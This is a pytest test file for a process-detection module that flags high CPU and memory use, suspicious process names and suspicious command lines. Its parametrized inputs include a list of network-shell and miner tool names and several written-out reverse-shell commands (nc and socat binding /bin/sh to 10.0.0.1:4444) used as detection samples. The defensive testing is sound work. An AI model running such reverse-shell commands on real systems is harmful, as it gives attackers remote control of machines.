
import pytest

from detection.process_rules import (
    analyze_processes,
    _cpu_high_counts,
    _cpu_alerted,
)


def make_process(
    pid=1234,
    name="python",
    executable="/usr/bin/python",
    command_line=None,
    cpu=10,
    memory=5,
):
    return {
        "pid": pid,
        "ppid": 100,
        "name": name,
        "username": "testuser",
        "executable": executable,
        "command_line": command_line or ["python", "app.py"],
        "status": "running",
        "created": "2026-11-24T12:00:00+00:00",
        "cpu_percent": cpu,
        "memory_percent": memory,
        "memory_rss_mb": 50,
    }


@pytest.fixture(autouse=True)
def reset_cpu_state():
    _cpu_high_counts.clear()
    _cpu_alerted.clear()
    yield
    _cpu_high_counts.clear()
    _cpu_alerted.clear()


def get_rule_ids(process):
    return {
        finding["rule_id"]
        for finding in analyze_processes([process])
    }


def test_normal_process():
    assert analyze_processes([make_process()]) == []


@pytest.mark.parametrize(
    "name",
    ["nc", "ncat", "netcat", "socat", "xmrig", "cryptominer"],
)
def test_suspicious_process_name(name):
    assert "PROC-003" in get_rule_ids(make_process(name=name))


def test_high_memory_usage():
    process = make_process(memory=25)
    findings = analyze_processes([process])
    assert "PROC-002" in {f["rule_id"] for f in findings}


def test_sustained_high_cpu_usage():
    process = make_process(cpu=90)
    for _ in range(2):
        assert "PROC-001" not in get_rule_ids(process)
    assert "PROC-001" in get_rule_ids(process)


def test_high_cpu_alert_not_repeated():
    process = make_process(cpu=90)
    for _ in range(3):
        analyze_processes([process])
    assert "PROC-001" not in get_rule_ids(process)


def test_high_cpu_counter_resets():
    process = make_process(cpu=90)
    analyze_processes([process])
    analyze_processes([process])
    process["cpu_percent"] = 10
    analyze_processes([process])
    process["cpu_percent"] = 90
    analyze_processes([process])
    assert "PROC-001" not in get_rule_ids(process)


@pytest.mark.parametrize(
    "command",
    [
        ["bash", "-i"],
        ["nc", "-e", "/bin/sh", "10.0.0.1", "4444"],
        ["socat", "TCP:10.0.0.1:4444", "EXEC:/bin/sh"],
        ["python3", "-c", "import socket, subprocess"],
    ],
)
def test_suspicious_command_line(command):
    assert "PROC-005" in get_rule_ids(
        make_process(command_line=command)
    )


def test_normal_command_line():
    assert "PROC-005" not in get_rule_ids(
        make_process(command_line=["python", "server.py"])
    )


def test_missing_command_line():
    process = make_process(command_line=[])
    assert "PROC-005" not in get_rule_ids(process)


def test_system_idle_process_ignored():
    process = make_process(pid=0, name="System Idle Process")
    assert analyze_processes([process]) == []


def test_finding_structure():
    findings = analyze_processes([
        make_process(name="ncat")
    ])
    finding = next(
        f for f in findings if f["rule_id"] == "PROC-003"
    )
    assert finding["severity"]
    assert finding["title"]
    assert finding["description"]
    assert finding["pid"] == 1234
    assert finding["process_name"] == "ncat"
    assert finding["evidence"]
